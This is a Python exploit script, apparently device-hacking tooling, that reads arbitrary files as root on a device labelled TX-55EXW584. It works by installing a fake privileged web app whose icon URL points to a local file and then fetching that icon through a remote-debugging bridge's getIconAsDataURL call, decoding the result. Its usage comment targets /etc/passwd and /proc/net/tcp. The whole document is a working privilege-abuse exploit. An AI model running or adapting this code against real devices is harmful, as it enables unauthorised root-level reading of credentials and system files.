# Reusable root-read helper for the TX-55EXW584.
# Reads any file as root via webappsActor.getIconAsDataURL, reusing ONE hosted app id so
# the app registry does not grow on every read.
#
# Copy to /tmp (imports bridge_client) with rdp_bridge.py running:
#   python3 -I /tmp/rr.py /proc/net/tcp /etc/passwd ...
import sys, json, base64
sys.path.insert(0, '/tmp')
from bridge_client import req

AID = "rdreuse1"
ORIGIN = "app://" + AID
MU = ORIGIN + "/manifest.webapp"

def readfile(path, timeout=30):
    man = {"name": "FR", "version": "1.0", "launch_path": "/index.html",
           "type": "privileged", "icons": {"128": "file://" + path}}
    params = {"appId": AID, "manifest": man,
              "metadata": {"origin": ORIGIN, "manifestURL": MU, "installOrigin": ORIGIN}}
    r = req({"op": "webapps", "type": "install", "params": params,
             "want": ["appId", "error"], "timeout": 20})
    if not any("appId" in p for p in r.get("packets", [])):
        return None, "install failed: " + json.dumps(r)[:300]
    r = req({"op": "webapps", "type": "getIconAsDataURL",
             "params": {"manifestURL": MU, "size": 128},
             "want": ["url", "error", "noIcon"], "timeout": timeout})
    url = None
    for p in r.get("packets", []):
        if "url" in p:
            url = p["url"]
        if p.get("error"):
            return None, "actor err " + str(p)[:200]
        if p.get("noIcon"):
            return None, "noIcon"
    if url is None:
        return None, "no url: " + json.dumps(r)[:200]
    if isinstance(url, dict) and url.get("type") == "longString":
        actor, length, chunks, s = url["actor"], url["length"], [], 0
        while s < length:
            e = min(s + 262144, length)
            rr = req({"op": "raw", "to": actor, "type": "substring",
                      "params": {"start": s, "end": e}, "want": ["substring"], "timeout": 30})
            sub = next((o["substring"] for o in rr.get("packets", []) if "substring" in o), "")
            if not sub:
                break
            chunks.append(sub)
            s = e
        url = "".join(chunks)
    if not isinstance(url, str):
        return None, "url type " + str(type(url))
    if "," in url:
        head, b64 = url.split(",", 1)
        try:
            return base64.b64decode(b64), head
        except Exception as e:
            return None, "b64 " + str(e)
    return url.encode(), "raw"

if __name__ == "__main__":
    for p in sys.argv[1:]:
        data, meta = readfile(p)
        print("=====", p, "(", meta, ")")
        if data is None:
            print("  FAIL", meta)
            continue
        print("  bytes:", len(data))
        # Replace invalid UTF-8 bytes and cap the number of characters printed.
        print(data.decode("utf-8", "replace")[:800])
